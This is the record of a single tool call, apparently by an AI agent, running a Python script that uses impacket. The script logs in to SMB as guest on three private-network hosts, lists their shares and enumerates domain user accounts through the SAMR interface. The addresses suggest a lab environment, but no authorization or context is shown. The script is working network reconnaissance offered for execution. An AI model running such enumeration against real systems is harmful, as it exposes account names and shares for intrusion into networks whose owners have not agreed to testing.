# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'PY'\nfrom impacket.smbconnection import SMBConnection\nfrom impacket.dcerpc.v5 import transport, samr\n\ndef enum_users(ip):\n    print('='*25, ip)\n    try:\n        conn=SMBConnection(remoteName='x', remoteHost=ip, sess_port=445, timeout=15)\n        conn.login('guest','','')\n        print('  guest smb login OK')\n    except Exception as e:\n        print('  guest smb login FAIL', str(e)[:120]); return\n    try:\n        for sh in conn.listShares():\n            print('  share:', sh['shi1_netname'][:-1])\n    except Exception as e:\n        print('  listShares ERR', str(e)[:80])\n    try:\n        rpctransport=transport.SMBTransport(ip, 445, r'\\samr', smb_connection=conn)\n        dce=rpctransport.get_dce_rpc(); dce.connect(); dce.bind(samr.MSRPC_UUID_SAMR)\n        resp=samr.hSamrConnect(dce)\n        sh=resp['ServerHandle']\n        resp=samr.hSamrEnumerateDomainsInSamServer(dce, sh)\n        doms=[d['Name'] for d in resp['Buffer']['Buffer']]\n        print('  samr domains:', doms)\n        for d in doms:\n            if d.upper()=='BUILTIN': continue\n            r=samr.hSamrLookupDomainInSamServer(dce, sh, d)\n            dh=samr.hSamrOpenDomain(dce, sh, domainId=r['DomainId'])['DomainHandle']\n            try:\n                er=samr.hSamrEnumerateUsersInDomain(dce, dh, samr.USER_NORMAL_ACCOUNT|samr.USER_WORKSTATION_TRUST_ACCOUNT)\n                names=[u['Name'] for u in er['Buffer']['Buffer']]\n                print(f'  domain {d}: {len(names)} accounts')\n                print('   ', ', '.join(names[:60]))\n            except Exception as e:\n                print(f'  enum users in {d} ERR', str(e)[:100])\n    except Exception as e:\n        print('  SAMR ERR', type(e).__name__, str(e)[:160])\n    conn.logoff(); conn.close()\n\nfor ip in ['192.168.56.22','192.168.56.23','192.168.56.11']:\n    enum_users(ip)\nPY","timeout":180},"identifier":"samr_guest_enum_users"}
```

